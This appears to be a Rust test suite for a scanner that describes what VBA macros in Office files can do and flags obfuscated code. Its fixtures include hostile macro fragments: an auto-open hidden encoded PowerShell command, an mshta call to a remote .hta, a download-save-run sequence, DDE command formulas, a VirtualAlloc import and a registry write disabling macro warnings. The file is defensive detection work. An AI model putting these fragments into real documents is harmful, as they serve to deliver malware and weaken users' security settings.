//! AT-MAC-06: what the summary says about code with known answers, and what it never says.
use super::super::{scan, Brackets};
use super::*;
use crate::intake::Severity;

fn say(source: &str) -> Summary {
    of(source, ["Helper"].into_iter())
}
fn has(list: &[Said], text: &str) -> bool {
    list.iter().any(|s| s.says.contains(text))
}
fn lines_of(list: &[Said], text: &str) -> Vec<u32> {
    let found = list.iter().find(|s| s.says.contains(text));
    found.map(|s| s.lines.clone()).unwrap_or_default()
}

/// Code, and what it can do. Everything else has to be listed as not found.
const DOES: &[(&str, &[Ability])] = &[
    ("Range(\"A1\").Value = Trim(Range(\"A2\").Value)", &[]),
    ("MsgBox \"Done\"", &[]),
    ("Private Sub Workbook_Open()\nEnd Sub", &[Itself]),
    ("Sub AutoOpen()\nEnd Sub", &[Itself]),
    (
        "Private Sub Worksheet_Change(ByVal Target As Range)\nEnd Sub",
        &[Itself],
    ),
    ("Private WithEvents app As Application", &[Itself]),
    ("Application.OnTime Now + 1, \"Later\"", &[Itself]),
    ("Shell \"notepad.exe\", vbNormalFocus", &[Programs]),
    ("x = Shell(path)", &[Programs]),
    ("VBA.Interaction.Shell path", &[Programs]),
    ("If ready Then Shell path", &[Programs]),
    ("sHeLl    path", &[Programs]),
    ("Shell _\n    path", &[Programs]),
    ("[Shell] path", &[Programs]),
    (
        "Set s = CreateObject(\"WScript.Shell\")",
        &[Programs, Settings],
    ),
    (
        "Set s = CreateObject(\"WScr\" & \"ipt.Sh\" + \"ell\")",
        &[Programs, Settings],
    ),
    (
        "Set s = CreateObject _\n  (\"WScript.Shell\")",
        &[Programs, Settings],
    ),
    ("Dim s As New WshShell", &[Programs, Settings]),
    (
        "Set w = GetObject(\"winmgmts:\\\\\" & pc & \"\\root\\cimv2\")",
        &[Programs, Settings],
    ),
    ("Set h = CreateObject(\"MSXML2.XMLHTTP.6.0\")", &[Internet]),
    ("Dim h As New MSXML2.XMLHTTP60", &[Internet]),
    (
        "ThisWorkbook.FollowHyperlink \"https://example.org\"",
        &[Internet, Open],
    ),
    (
        "Set o = CreateObject(\"Outlook.Application\")",
        &[Email, Office],
    ),
    (
        "Set o = GetObject(, \"Outlook.Application\")",
        &[Email, Office],
    ),
    ("Dim o As New Outlook.Application", &[Email, Office]),
    ("ActiveWorkbook.SendMail who", &[Email]),
    ("Set b = Workbooks.Open(path)", &[Open]),
    ("Open path For Input As #1", &[Open]),
    ("Open path For Output As #1", &[Change]),
    ("Open path For Binary As #1", &[Open, Change]),
    ("If Dir(path) = \"\" Then MkDir path", &[Open, Change]),
    ("ActiveWorkbook.SaveAs path", &[Change]),
    ("With ActiveWorkbook: .Save: End With", &[Change]),
    ("SaveCopyAs path", &[Change]),
    ("Set d = OpenDatabase(path)", &[Open, Data]),
    ("book.Close SaveChanges:=True", &[Change]),
    ("Name old As fresh", &[Change]),
    (
        "Set f = CreateObject(\"Scripting.FileSystemObject\")",
        &[Open, Change, Delete],
    ),
    ("Kill path", &[Delete]),
    ("10 Kill path", &[Delete]),
    ("If old Then Kill path Else Beep", &[Delete]),
    ("SaveSetting \"a\", \"b\", \"c\", 1", &[Settings]),
    ("Application.DisplayAlerts = False", &[Settings]),
    ("Set w = CreateObject(\"Word.Application\")", &[Office]),
    ("Set c = CreateObject(\"ADODB.Connection\")", &[Data]),
    ("s.QueryTables.Add where, place", &[Data, Internet, Open]),
    (
        "ThisWorkbook.VBProject.VBComponents.Import path",
        &[Code, Open, Internet],
    ),
    // In a With, a value can start with a dot or a "!".
    ("With b: Open .Path For Input As #1", &[Open]),
    ("With b: Name .Path As .Other", &[Change]),
    ("With b: SetAttr .Path, 0", &[Change]),
    ("With b: Shell .Path", &[Programs]),
    ("With b\n    Shell _\n        .Path\nEnd With", &[Programs]),
    ("With b: Kill .Path", &[Delete]),
    ("With records: Kill !Path", &[Delete]),
    ("With b: FileCopy .Path, .Other", &[Change]),
    // An apostrophe in square brackets is part of a name.
    ("x = ['Data Sheet'!A1]: Shell path", &[Programs]),
    (
        "x = ['Data Sheet'!A1]: Kill path ' and a comment",
        &[Delete],
    ),
    ("Kill ['Data Sheet'!A1]", &[Delete]),
    ("ActiveWorkbook.Close True", &[Change]),
    ("ActiveWorkbook.Close(keep)", &[Change]),
    ("Workbooks(1).Close wdSaveChanges", &[Change]),
    ("ActiveSheet.Hyperlinks(1).Follow", &[Internet, Open]),
    ("WebBrowser1.Navigate address", &[Internet]),
    (
        "ActiveSheet.QueryTables(1).Refresh",
        &[Internet, Open, Data],
    ),
    ("Range(\"A1\").QueryTable.Refresh", &[Internet, Open, Data]),
    (
        "ActiveDocument.MailMerge.OpenDataSource Name:=path",
        &[Internet, Open, Data],
    ),
    ("ActiveDocument.MailMerge.Execute", &[Email, Change]),
    ("Set b = Workbooks.Add(path)", &[Open]),
    ("Documents.Add Template:=path", &[Open]),
    ("Sheets.Add Type:=path", &[Open]),
    ("Set i.Picture = LoadPicture(path)", &[Open]),
    ("ActiveWorkbook.XmlMaps(1).Import path", &[Internet, Open]),
    ("Documents.OpenNoRepairDialog path", &[Open]),
    ("part.Load path", &[Internet, Open]),
    ("channel = DDEInitiate(\"cmd\", \"/c calc\")", &[Programs]),
    (
        "Application.ActivateMicrosoftApp xlMicrosoftWord",
        &[Programs, Office],
    ),
    (
        "System.PrivateProfileString(\"\", \"HKEY_CURRENT_USER\\Software\", \"x\") = 1",
        &[Settings],
    ),
    ("Worksheets(1).OnCalculate = \"Go\"", &[Itself]),
    ("ActiveSheet.OnEntry = \"Go\"", &[Itself]),
    ("System.Connect path", &[Internet]),
    ("stdole.SavePicture p, path", &[Change]),
    ("Selection.InlineShapes.AddPicture path", &[Internet, Open]),
    ("ActiveWorkbook.CheckIn", &[Internet, Change]),
    (
        "d.ActionSettings(1).Action = ppActionRunProgram",
        &[Programs],
    ),
    ("Shapes(1).OLEFormat.Activate", &[Programs, Open]),
    ("ActiveSheet.OLEObjects(1).Activate", &[Programs, Open]),
    ("x.Activate", &[]),
    ("q.Connection = source", &[Internet, Open, Data]),
    ("Application.SendKeys \"{F5}\"", &[Keys]),
    (
        "Private Declare PtrSafe Function Go Lib \"shell32\" Alias \"ShellExecuteA\" () As Long",
        &[Programs],
    ),
    (
        "Declare Function URLDownloadToFileA Lib \"urlmon\" () As Long",
        &[Internet, Change],
    ),
];
#[test]
fn it_says_what_code_does_and_nothing_more() {
    for (source, about) in DOES {
        let said = say(source);
        let missing: Vec<_> = ALL.iter().filter(|a| !about.contains(a)).collect();
        let absent: Vec<_> = missing.iter().map(|a| a.phrase()).collect();
        if said.left_out.is_some() {
            assert_eq!(said.absent, [""; 0], "{source}");
        } else {
            assert_eq!(said.absent, absent, "{source}: {said:?}");
        }
        assert_eq!(said.can.is_empty(), about.is_empty(), "{source}: {said:?}");
        assert_eq!(said.unsure, [], "{source}");
        assert!(said.can.iter().all(|s| !s.lines.is_empty()), "{source}");
    }
    // Every ability has an example, so a new one can't be added without.
    for a in ALL {
        assert!(DOES.iter().any(|(_, about)| about.contains(&a)), "{a:?}");
    }
}
#[test]
fn comments_text_and_names_never_count_as_doing_something() {
    for source in [
        "' Shell \"cmd.exe\"",
        "Rem Kill path",
        "x = 1: Rem Kill path",
        "If x Then Rem Kill path",
        "x = 1 ' Workbooks.Open path",
        "' a comment that goes on _\nShell path",
        "' and on _\n  and on _\n  Kill path",
        "MsgBox \"Shell path\"",
        "MsgBox \"Kill \"\" path\"",
        "MsgBox \"See https://example.org for help\"",
        "MsgBox \"Ask for powershell\"",
        "s = \"Sub Workbook_Open()\"",
        "Dim shell As Object",
        "shell = 1",
        "x = thing.Shell",
        "If kill Then x = 1",
        "Dim name As String",
        "Name = \"Budget\"",
        "Private Type Person\n    Name As String\n    Name(1 To 5) As String\nEnd Type",
        "If Application.DisplayAlerts = True Then x = 1",
        "x.Save = True",
        "Sub Workbook_Opening2()\nEnd Sub",
        "GoTo kill",
        "kill:",
        "book.Close SaveChanges:=False",
        "book.Close False",
        "book.Close",
        "records.Close",
        "Set b = Workbooks.Add",
        "Set b = Workbooks.Add(xlWBATWorksheet)",
        "Sheets.Add After:=Sheets(1)",
        "Range(\"A1:B2\").Merge",
        "Range(\"A1:B2\").Merge True",
        "Load UserForm1",
        "shell.Path = 1",
        "x = System.PrivateProfileString(\"a\", \"b\", \"c\")",
        "If sheet.OnCalculate = \"Go\" Then x = 1",
        "x = ['Data Sheet'!A1] ' Shell path",
        "x = [A1] ' it's [not] code: Kill path",
    ] {
        let said = say(source);
        assert_eq!(said.can, [], "{source}");
        assert_eq!(said.hides, [], "{source}");
    }
}
#[test]
fn what_the_rules_cant_tell_is_said_and_never_called_not_found() {
    for (source, text, about) in [
        (
            "MsgBox \"See https://example.org\"",
            "Mentions connecting to the internet",
            Internet,
        ),
        (
            "s = \"powershell -file a.ps1\"",
            "Mentions starting programs",
            Programs,
        ),
        (
            "' it goes on _\nShell path",
            "Mentions starting programs",
            Programs,
        ),
        ("x.Run what", "Runs something", Programs),
        ("x.Open what", "Opens something", Open),
        ("x.Refresh", "Refreshes something", Data),
        ("x.Merge path", "Merges something", Open),
        (
            "cell.Formula = \"=cmd|'/c calc'!A0\"",
            "formula that can start another program",
            Programs,
        ),
        (
            "cell.Formula = \"=1+cmd|'/c calc'!A0\"",
            "formula that can start another program",
            Programs,
        ),
        (
            "cell.Formula = \"=WEBSERVICE(A1)\"",
            "gets something from a web address",
            Internet,
        ),
        (
            "c = \"URL;https://example.org\"",
            "where to get data from",
            Data,
        ),
        (
            "Sub WebBrowser1_DocumentComplete()\nEnd Sub",
            "like those that Office runs by itself (WebBrowser1_DocumentComplete)",
            Itself,
        ),
        (
            "Sub TextBox1_Change()\nEnd Sub",
            "like those that Office runs by itself",
            Itself,
        ),
        (
            "Sub FileSave()\nEnd Sub",
            "instead of its own command (FileSave)",
            Itself,
        ),
        ("x.Send", "Sends something", Email),
        (
            "Sub Kill(x)\nEnd Sub\nSub A()\nKill 1\nEnd Sub",
            "of its own called Kill",
            Delete,
        ),
        (
            "Set l = GetObject(\"LDAP://rootDSE\")",
            "Uses something at an address (LDAP://rootDSE)",
            Internet,
        ),
        (
            "Sub Frame1_Layout()\nEnd Sub",
            "like those that Office runs by itself (Frame1_Layout)",
            Itself,
        ),
    ] {
        let said = say(source);
        assert!(has(&said.unsure, text), "{source}: {said:?}");
        assert!(!said.absent.contains(&about.phrase()), "{source}");
        assert_eq!(said.can, [], "{source}");
    }
    let said =
        say("Set a = CreateObject(\"Acme.Thing\")\nSet b = New Other.Thing\nSet c = New Helper");
    assert!(has(&said.unsure, "don\u{2019}t know (Acme.Thing)"));
    assert!(has(&said.unsure, "don\u{2019}t know (Other.Thing)"));
    assert_eq!(
        said.unsure.len(),
        2,
        "the file's own class is code that's here"
    );
    // It's plain what x.Open is once something that opens has been found.
    assert_eq!(say("Set b = Workbooks.Open(p)\nx.Open").unsure, []);
    // VBA's own Kill is the real one, whatever the file has.
    let said = say("Sub Kill(x)\nEnd Sub\nSub A()\nVBA.Kill 1\nEnd Sub");
    assert!(has(&said.can, "Delete"));
}
#[test]
fn code_that_hides_what_it_does_is_said_first() {
    let spelled = format!("x = {}", ["Chr(65)"; 25].join(" & "));
    let long = format!("x = \"{}\"", "QUJD".repeat(60));
    for (source, text) in [
        ("Set o = CreateObject(what)", "works out which one"),
        (
            "Set o = CreateObject(\"WScript.\" & what)",
            "works out which one",
        ),
        (
            "Set o = CreateObject(Chr(87) & \"Script.Shell\")",
            "works out which one",
        ),
        (
            "Set o = CreateObject(\"WScript.Shell\"",
            "works out which one",
        ),
        (
            "Set o = GetObject(\"new:72C24DD5-D70A-438B-8A42-98424B88AFB8\")",
            "named by its ID",
        ),
        ("CallByName x, y, 1", "Picks what to use by its name"),
        ("Application.Run what", "Picks which macro to run"),
        (
            "Application.Run \"Other.xlsm!Go\"",
            "can be in another file",
        ),
        (
            "x = ExecuteExcel4Macro(\"EXEC(1)\")",
            "old kind of Excel macro",
        ),
        ("x = StrReverse(\"llehS\")", "back to front"),
        ("x = Evaluate(\"A\" & n)", "formula"),
        ("Application.SendKeys \"x\"", "Presses keys"),
        ("m.CodeModule.AddFromString text", "Can change macro code"),
        (
            "Declare Sub Sleep Lib \"kernel32\" (ByVal ms As Long)",
            "isn\u{2019}t in this file",
        ),
        ("Sh\u{200b}ell path", "can\u{2019}t be seen"),
        (&spelled, "one character at a time"),
        (&long, "unreadable text"),
    ] {
        assert!(has(&say(source).hides, text), "{source}: {:?}", say(source));
    }
    assert_eq!(say("Application.Run \"Tidy\"").hides, []);
    assert_eq!(say("x = Chr(10) & Chr(34)").hides, []);
}
#[test]
fn every_line_says_where() {
    let said = say("x = 1\nKill a\ny = 2\nKill b\nIf z Then Kill c: Kill d");
    assert_eq!(lines_of(&said.can, "Delete"), [2, 4, 5]);
    let said = say(&"Kill a\n".repeat(20));
    assert_eq!(lines_of(&said.can, "Delete"), [1, 2, 3, 4, 5]);
    assert_eq!(said.can[0].more, 15);
}
/// The findings and this read the same code. If a rule is added there and nobody thinks of this, the page could say that
/// something wasn't found right above a finding that points at it.
#[test]
fn nothing_a_finding_points_at_is_called_not_found() {
    let rules = super::super::RULES.split("mod tests {").next().unwrap();
    let rule = |t: &&str| {
        t.contains('-')
            && t.bytes().all(|b| b.is_ascii_lowercase() || b == b'-')
            && !t.starts_with('-')
    };
    let mut names: Vec<&str> = rules.split('"').filter(rule).collect();
    names.sort_unstable();
    names.dedup();
    assert!(names.len() > 18, "{names:?}");
    for name in names {
        assert!(FINDINGS.iter().any(|(r, _, _)| *r == name), "{name}");
    }
    for source in CODE
        .iter()
        .map(|(s, _)| *s)
        .chain(DOES.iter().map(|(s, _)| *s))
    {
        let said = say(source);
        for f in review(source) {
            let about = FINDINGS
                .iter()
                .filter(|(r, d, _)| *r == f.rule && f.detail.starts_with(d));
            assert!(about.clone().count() > 0, "{}: {}", f.rule, f.detail);
            for a in about.flat_map(|(_, _, a)| a.iter()) {
                assert!(!said.absent.contains(&a.phrase()), "{source}: {}", f.detail);
            }
        }
    }
}
/// With something in the file that no rule can see into, nobody can say what it doesn't do.
#[test]
fn theres_no_list_when_it_couldnt_be_right() {
    for (source, why) in [
        ("Set o = CreateObject(\"MMC20.Application\")", STRANGE),
        ("Set o = New Acme.Thing", STRANGE),
        ("Set o = GetObject(\"LDAP://rootDSE\")", STRANGE),
        ("Set o = CreateObject(what)", HIDDEN),
        (
            "Declare Sub Sleep Lib \"kernel32\" (ByVal ms As Long)",
            HIDDEN,
        ),
        ("d.AttachedTemplate = path", HIDDEN),
        ("AddIns(1).Installed = True", HIDDEN),
        ("Application.AltStartupPath = path", HIDDEN),
        (
            "Set o = CreateObject(\"Acme.Thing\")\nApplication.Run what",
            HIDDEN,
        ),
    ] {
        let said = say(source);
        assert_eq!(said.absent, [""; 0], "{source}");
        assert_eq!(said.left_out, Some(why), "{source}: {said:?}");
    }
    assert_eq!(say("x = 1").left_out, None);
    assert_eq!(say("Shell path").left_out, None);
}
/// What the page says it looked for comes from the rules themselves.
#[test]
fn it_only_says_not_found_for_what_it_looks_for() {
    for a in ALL {
        let looked = SIGNS
            .iter()
            .any(|s| s.goes == Goes::Can && s.about.contains(&a) && !s.names.is_empty());
        assert!(looked, "{a:?}");
    }
    let nothing = say("x = 1");
    assert_eq!(nothing.absent.len(), ALL.len());
    // With more findings than fit, nobody knows what was left out.
    let many: String = (0..600)
        .map(|i| format!("Declare Function f{i} Lib \"lib{i}\" () As Long\n"))
        .collect();
    let said = say(&many);
    assert_eq!(said.absent, [""; 0]);
    assert!(has(&said.hides, "more to point out"));
    assert!(said.hides.iter().all(|s| !s.lines.contains(&0)));
}
#[test]
fn it_never_judges() {
    let mut words: Vec<&str> = SIGNS.iter().map(|s| s.says).collect();
    words.extend(ALL.iter().map(|a| a.phrase()));
    words.extend(UNSEEN);
    words.extend([ABOUT, NOTHING, WHICH, LOOK, HIDDEN, STRANGE]);
    for text in words {
        let text = text.to_lowercase();
        for judging in [
            "safe",
            "harmless",
            "risk",
            "trust",
            "clean",
            "dangerous",
            "malicious",
            "suspicious",
            "nothing to worry",
            "ok to",
        ] {
            assert!(!text.contains(judging), "{text}");
        }
    }
}
/// Code with findings that were known before this existed: the rule, how serious it is, and the line.
const CODE: &[(&str, &str)] = &[
    ("Sub Total()\n    Range(\"A1\").Value = 1\nEnd Sub", ""),
    ("Private Sub Workbook_Open()\n    Shell \"powershell -w hidden -enc SQBFAFgA\"\nEnd Sub", "high encoded-command 2, medium macro-autorun 1, medium macro-runs-program 2"),
    ("Set h = CreateObject(\"MSXML2.XMLHTTP\")\ns.SaveToFile p, 2\nShell p", "high macro-download-and-run 1, medium network-command 1, medium macro-files 2, medium macro-runs-program 3"),
    ("Shell \"mshta http://x.example/a.hta\"", "high system-tool-abuse 1, medium network-command 1, medium macro-runs-program 1"),
    ("Declare PtrSafe Function VirtualAlloc Lib \"kernel32\" () As LongPtr", "high native-injection 1, medium macro-windows-api 1"),
    ("w.RegWrite \"HKCU\\Security\\VBAWarnings\", 1", "high macro-security-tamper 1, medium macro-registry 1"),
    ("' goes on _\nShell p", "medium macro-runs-program 2"),
    ("MsgBox \"cmd.exe\"", "medium macro-runs-program 1"),
    ("MsgBox \"mimikatz\"", "high credential-theft 1"),
    ("Kill a\nKill b", "medium macro-files 1"),
    ("Set o = CreateObject(x)", "medium macro-dynamic-code 1"),
    ("Dim c As ADODB.Connection", "low macro-database 1"),
    ("Set o = CreateObject(\"Outlook.Application\")", "medium macro-email 1"),
    ("GetObject(\"winmgmts:\")", "medium macro-wmi 1"),
    ("ThisWorkbook.VBProject.Name", "medium macro-changes-macros 1"),
    ("SendKeys \"x\"", "medium macro-sendkeys 1"),
    ("Application.DisplayAlerts = False\nSet b = Workbooks.Open(p)", ""),
];
/// What's blocked, and what's said about it, stays the same. The summary only reads what the findings say, and the rules
/// for those didn't change when it was added.
#[test]
fn the_findings_are_what_they_were() {
    for (source, expected) in CODE {
        let before = listed(source);
        say(source);
        assert_eq!(
            (before.as_str(), listed(source).as_str()),
            (*expected, *expected),
            "{source}"
        );
    }
}
fn listed(source: &str) -> String {
    let level = |s| match s {
        Severity::High => "high",
        Severity::Medium => "medium",
        _ => "low",
    };
    let one = |f: &crate::intake::Finding| {
        format!("{} {} {}", level(f.severity), f.rule, f.line.unwrap_or(0))
    };
    review(source)
        .iter()
        .map(one)
        .collect::<Vec<_>>()
        .join(", ")
}
/// What the findings say since they read more of the code. Each of these had none, or fewer.
const MORE: &[(&str, &str)] = &[
    ("With b: Shell .Path", "medium macro-runs-program 1"),
    (
        "x = ['Data Sheet'!A1]: Shell \"calc\"",
        "medium macro-runs-program 1",
    ),
    (
        "x = ['Data Sheet'!A1]: Shell \"powershell -enc SQBF\"",
        "high encoded-command 1, medium macro-runs-program 1",
    ),
    ("x = [a\"b]: Shell \"calc\"", "medium macro-runs-program 1"),
    ("x = [\"a]: Shell \"calc\"", "medium macro-runs-program 1"),
    ("Dim o As New Outlook.Application", "medium macro-email 1"),
    ("Set h = New MSXML2.XMLHTTP60", "medium network-command 1"),
    ("Set s = New WshShell", "medium macro-runs-program 1"),
    (
        "Set f = New Scripting.FileSystemObject",
        "medium macro-files 1",
    ),
    (
        "c = DDEInitiate(\"cmd\", \"x\")",
        "medium macro-runs-program 1",
    ),
    (
        "c.Formula = \"=cmd|'/c calc'!A0\"",
        "medium macro-runs-program 1",
    ),
    ("WebBrowser1.Navigate x", "medium network-command 1"),
    (
        "System.PrivateProfileString(a, b, c) = 1",
        "medium macro-registry 1",
    ),
    (
        "Worksheets(1).OnCalculate = \"Go\"",
        "medium macro-autorun 1",
    ),
    (
        "Sub WebBrowser1_DocumentComplete()",
        "medium macro-autorun 1",
    ),
    // Only explained. A library made with New doesn't count towards what's blocked.
    (
        "Set h = New MSXML2.XMLHTTP60\ns.SaveToFile p\nShell p",
        "medium network-command 1, medium macro-files 2, medium macro-runs-program 3",
    ),
    // Still nothing.
    ("x = ['Data Sheet'!A1] ' Shell \"calc\"", ""),
    ("Dim shell: shell.Path = 1", ""),
    ("MsgBox \"a | b!\"", ""),
    ("Set c = New Collection", ""),
];
#[test]
fn the_findings_see_code_that_was_hidden_from_them() {
    for (source, expected) in MORE {
        assert_eq!(listed(source), *expected, "{source}");
    }
}
/// Every way to put these together: what the reader saw before square brackets meant anything is still there, in one piece.
#[test]
fn brackets_never_hide_what_was_read_without_them() {
    let parts = ["[", "]", "'", "\"", "Shell x", ": ", "a", "\"b c\"", " _"];
    let mut all = vec![String::new()];
    for _ in 0..5 {
        let longer = all
            .iter()
            .flat_map(|a| parts.iter().map(move |p| a.clone() + p));
        all = longer.collect();
        for line in &all {
            let (plain, read) = (scan(line, Brackets::Nothing).tokens, tokens(line));
            assert_eq!(read.tokens.len(), read.gaps.len(), "{line}");
            let kept = plain.is_empty() || read.tokens.windows(plain.len()).any(|w| w == plain);
            assert!(kept, "{line}: {plain:?} {:?}", read.tokens);
        }
    }
}
#[test]
fn code_made_to_be_slow_is_read_quickly() {
    // Reading one of these took minutes at the biggest size, when a line with many names was read again for each of them.
    const SIZE: usize = 400_000;
    let same = |one: &str| one.repeat(SIZE / one.len());
    let each = |one: fn(usize) -> String| {
        let mut out = String::new();
        for n in 0.. {
            if out.len() >= SIZE {
                break;
            }
            out += &one(n);
        }
        out
    };
    let mut all: Vec<String> = [
        "Sub AutoOpen(): ",
        "Sub Workbook_x(): ",
        "Sub F_Layout()\n",
        "CreateObject(",
        "GetObject a, ",
        "Evaluate(",
        "System.PrivateProfileString(",
        "(",
        ")",
        "((\"a\") ) & ",
        "[",
        "]",
        "['",
        "[\"",
        "['a'!A1]: ",
        "\"",
        "\"a\" & (",
        "a _\n",
        "Shell _\n",
        "' a _\n",
        "\"a\" & _\n",
        "x.y.",
        "x(1).",
        "Kill .x: ",
        "Open a For ",
        "New a.b.c.d ",
        "Then Rem ",
        "\n",
    ]
    .map(same)
    .into();
    all.push(each(|n| format!("Sub F{n}_Layout(): ")));
    all.push(each(|n| format!("Sub F{n}_Layout()\n")));
    all.push(each(|n| format!("Sub Chart_{n}(): ")));
    all.push(each(|n| format!("New a{n}.b: ")));
    // Bigger, because this one was only slow at a few times the size.
    let programs = (0..50_000).map(|n| format!("CreateObject(\"a{n}\"): \"b{n}\": "));
    all.push(programs.collect());
    all.push(each(|n| format!("Declare Function f{n} Lib \"l{n}\" ()\n")));
    all.push("GetObject ".repeat(290) + "a, \"" + &same("b") + "\"");
    all.push(format!("Sub Chart_{}()", same("b")));
    for source in &all {
        let started = crate::used();
        super::super::spoken(source);
        let said = say(source);
        let took = crate::used() - started;
        let start: String = source.chars().take(30).collect();
        assert!(took.as_secs() < 8, "{start} took {took:?}");
        for list in [&said.hides, &said.can, &said.unsure] {
            assert!(list.len() <= MOST + 2);
            assert!(list.iter().all(|s| s.says.len() < 1000), "{start}");
        }
    }
}
